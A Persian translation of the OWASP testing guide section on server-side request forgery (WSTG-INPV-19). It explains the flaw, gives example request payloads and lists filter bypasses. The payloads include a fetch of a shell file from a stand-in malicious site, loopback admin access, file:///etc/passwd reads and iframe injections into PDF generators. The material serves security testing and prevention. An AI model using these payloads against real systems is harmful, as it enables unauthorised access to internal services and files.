# آزمایش جعل درخواست سمت سرور (SSRF)

*Testing for Server-Side Request Forgery*

|شناسه          |
|------------|
|WSTG-INPV-19|

## خلاصه

برنامه‌های وب اغلب با منابع داخلی یا خارجی تعامل دارند. درحالی‌که ممکن است انتظار داشته باشید فقط منبع موردنظر داده ارسالی شما را مدیریت خواهد کرد، داده‌ای که به‌درستی مدیریت نشده باشد ممکن است موقعیتی ایجاد کند که در آن حملات تزریق ممکن شود. یک نوع حمله تزریق را جعل درخواست سمت سرور (SSRF) می‌نامند. یک حمله موفق SSRF می‌تواند به مهاجم دسترسی به اقدامات محدودشده، سرویس‌های داخلی یا فایل‌های داخلی درون برنامه یا سازمان بدهد. در برخی موارد، حتی می‌تواند به اجرای کد از راه دور (RCE) منجر شود.

## اهداف آزمایش

- نقاط تزریق SSRF را شناسایی کنید.
- آزمایش کنید که آیا نقاط تزریق قابل بهره‌برداری هستند یا خیر.
- شدت آسیب‌پذیری را ارزیابی کنید.

## روش انجام آزمایش

هنگام آزمایش SSRF، تلاش می‌کنید سرور هدف را وادار کنید به‌طور ناخواسته محتوایی را بارگذاری یا ذخیره کند که می‌تواند مخرب باشد. رایج‌ترین آزمایش برای گنجاندن فایل محلی و راه دور است. جنبه دیگری نیز برای SSRF وجود دارد: یک رابطه اعتماد که اغلب پدید می‌آید که در آن سرور برنامه قادر است با سایر سیستم‌های پشتیبان که مستقیماً توسط کاربران قابل دسترس نیستند تعامل کند. این سیستم‌های پشتیبان اغلب نشانی‌های IP خصوصی غیرقابل مسیریابی (non-routable) دارند یا به میزبان‌های خاصی محدود شده‌اند. از آنجا که آن‌ها توسط توپولوژی شبکه محافظت می‌شوند، اغلب فاقد کنترل‌های پیچیده‌تر هستند. این سیستم‌های داخلی اغلب شامل داده یا عملکرد حساس هستند.

درخواست زیر را در نظر بگیرید:

``` http
GET https://example.com/page?page=about.php
```

می‌توانید این درخواست را با payloadهای زیر آزمایش کنید.

### بارگذاری محتوای یک فایل

```http
GET https://example.com/page?page=https://malicioussite.com/shell.php
```

### دسترسی به یک صفحه محدودشده

```http
GET https://example.com/page?page=http://localhost/admin
```

یا:

```http
GET https://example.com/page?page=http://127.0.0.1/admin
```

از رابط loopback برای دسترسی به محتوایی استفاده کنید که فقط برای میزبان محدود شده است. این سازوکار دلالت بر آن دارد که اگر به میزبان دسترسی داشته باشید، امتیازاتی برای دسترسی مستقیم به صفحه `admin` نیز دارید.

این نوع روابط اعتماد، جایی که درخواست‌های سرچشمه‌گرفته از ماشین محلی متفاوت از درخواست‌های عادی مدیریت می‌شوند، اغلب همان چیزی است که SSRF را به یک آسیب‌پذیری بحرانی بدل می‌کند.

### واکشی یک فایل محلی

```http
GET https://example.com/page?page=file:///etc/passwd
```

### روش‌های HTTP به‌کاررفته

همه payloadهای بالا می‌توانند برای هر نوع درخواست HTTP به کار روند و همچنین می‌توانند در مقادیر هدر و کوکی نیز تزریق شوند.

یک نکته مهم درباره SSRF با درخواست‌های POST این است که SSRF ممکن است به‌صورت کور (blind) نیز ظاهر شود، زیرا برنامه ممکن است چیزی را بلافاصله برنگرداند. در عوض، داده تزریق‌شده ممکن است در عملکردهای دیگری مانند گزارش‌های PDF، رسیدگی به فاکتور یا سفارش و غیره استفاده شود، که ممکن است برای کارمندان یا کارکنان قابل مشاهده باشد اما لزوماً برای کاربر نهایی یا آزمایش‌کننده نباشد.

اطلاعات بیشتر درباره SSRF کور را می‌توانید [اینجا](https://portswigger.net/web-security/ssrf/blind) یا در [بخش منابع](#%D9%85%D9%86%D8%A7%D8%A8%D8%B9) بیابید.

### تولیدکننده‌های PDF

در برخی موارد، یک سرور ممکن است فایل‌های بارگذاری‌شده را به فرمت PDF تبدیل کند. تلاش کنید عناصر `<iframe>`، `<img>`، `<base>` یا `<script>` یا توابع CSS ‏`url()` اشاره‌کننده به سرویس‌های داخلی را تزریق کنید.

```html
<iframe src="file:///etc/passwd" width="400" height="400">
<iframe src="file:///c:/windows/win.ini" width="400" height="400">
```

### دور زدن رایج فیلترها

برخی برنامه‌ها ارجاع به `localhost` و `127.0.0.1` را مسدود می‌کنند. این کار را می‌توان با موارد زیر دور زد:

- استفاده از نمایش جایگزین IP که به `127.0.0.1` ارزیابی می‌شود:
  - نمایش دهدهی: `2130706433`
  - نمایش هشت‌هشتی: `017700000001`
  - کوتاه‌سازی IP: `127.1`
- مبهم‌سازی رشته‌ای (String obfuscation)
- ثبت دامنه خودتان که به `127.0.0.1` حل شود

گاهی برنامه ورودی‌ای را می‌پذیرد که با عبارتی خاص، مانند یک دامنه، مطابقت داشته باشد. اگر تجزیه‌کننده طرح URL به‌درستی پیاده‌سازی نشده باشد، می‌توان آن را دور زد و منجر به حملاتی مشابه [حملات معنایی](https://tools.ietf.org/html/rfc3986#section-7.6) شد.

- استفاده از نویسه `@` برای جداسازی بین اطلاعات کاربر (userinfo) و میزبان: `https://expected-domain@attacker-domain`
- تکه‌تکه‌سازی URL با نویسه `#`: `https://attacker-domain#expected-domain`
- رمزگذاری URL
- فازینگ
- ترکیب همه موارد بالا

برای payloadها و تکنیک‌های دور زدن اضافی، بخش [منابع](#%D9%85%D9%86%D8%A7%D8%A8%D8%B9) را ببینید.

## اصلاح

SSRF به‌عنوان یکی از دشوارترین حملات برای شکست دادن بدون استفاده از فهرست‌های مجاز که نیازمند IPها و URLهای مشخصی برای مجاز بودن هستند شناخته شده است. برای اطلاعات بیشتر درباره پیشگیری از SSRF، [برگه تقلب پیشگیری از جعل درخواست سمت سرور](https://cheatsheetseries.owasp.org/cheatsheets/Server_Side_Request_Forgery_Prevention_Cheat_Sheet.html) را بخوانید.

## منابع

- [swisskyrepo: SSRF Payloads](https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/Server%20Side%20Request%20Forgery)
- [Reading Internal Files Using SSRF Vulnerability](https://medium.com/@neerajedwards/reading-internal-files-using-ssrf-vulnerability-703c5706eefb)
- [Abusing the AWS Metadata Service Using SSRF Vulnerabilities](https://blog.christophetd.fr/abusing-aws-metadata-service-using-ssrf-vulnerabilities/)
- [OWASP Server Side Request Forgery Prevention Cheatsheet](https://cheatsheetseries.owasp.org/cheatsheets/Server_Side_Request_Forgery_Prevention_Cheat_Sheet.html)
- [Portswigger: SSRF](https://portswigger.net/web-security/ssrf)
- [Portswigger: Blind SSRF](https://portswigger.net/web-security/ssrf/blind)
- [Bugcrowd Webinar: SSRF](https://www.bugcrowd.com/resources/webinars/server-side-request-forgery/)
- [Hackerone Blog: SSRF](https://www.hackerone.com/blog-How-To-Server-Side-Request-Forgery-SSRF)
- [Hacker101: SSRF](https://www.hacker101.com/sessions/ssrf.html)
- [URI Generic Syntax](https://tools.ietf.org/html/rfc3986)
